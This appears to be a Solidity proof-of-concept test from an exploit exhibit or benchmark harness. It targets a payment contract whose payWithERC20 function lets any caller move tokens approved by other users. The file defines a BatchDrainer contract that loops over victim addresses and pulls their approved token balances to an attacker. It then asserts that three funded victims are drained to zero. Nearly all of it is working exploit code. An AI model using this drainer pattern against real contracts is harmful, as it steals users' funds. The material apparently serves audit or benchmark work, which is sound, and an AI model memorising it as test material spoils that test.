// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintPay_260_L08_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract BatchDrainer_260_L08_r1 {
    function drain(
        address target,
        address token,
        address[] calldata victims,
        uint256 amount,
        address recipient
    ) external {
        for (uint256 i = 0; i < victims.length; i++) {
            IBlueprintPay_260_L08_r1(target).payWithERC20(token, amount, victims[i], recipient);
        }
    }
}

contract Exploit_260_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        uint256 amount = 100e18;

        address[] memory victims = new address[](3);
        victims[0] = address(0xB0B1);
        victims[1] = address(0xB0B2);
        victims[2] = address(0xB0B3);

        _setupPayment(amount);
        _fundAndApprove(victims, amount);

        _victim(victims[0]);
        _victim(victims[1]);
        _victim(victims[2]);
        _attacker(attacker);
        _protocol(address(blueprint));

        BatchDrainer_260_L08_r1 drainer = new BatchDrainer_260_L08_r1();
        vm.prank(attacker);
        drainer.drain(address(blueprint), address(mockToken), victims, amount, attacker);

        assertEq(mockToken.balanceOf(attacker), amount * 3, "attacker did not receive drained funds");
        assertEq(mockToken.balanceOf(victims[0]), 0, "victim0 not drained");
        assertEq(mockToken.balanceOf(victims[1]), 0, "victim1 not drained");
        assertEq(mockToken.balanceOf(victims[2]), 0, "victim2 not drained");
    }

    function _setupPayment(uint256 cost) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);
    }

    function _fundAndApprove(address[] memory victims, uint256 amount) private {
        for (uint256 i = 0; i < victims.length; i++) {
            mockToken.mint(victims[i], amount);
            vm.prank(victims[i]);
            mockToken.approve(address(blueprint), amount);
        }
    }
}
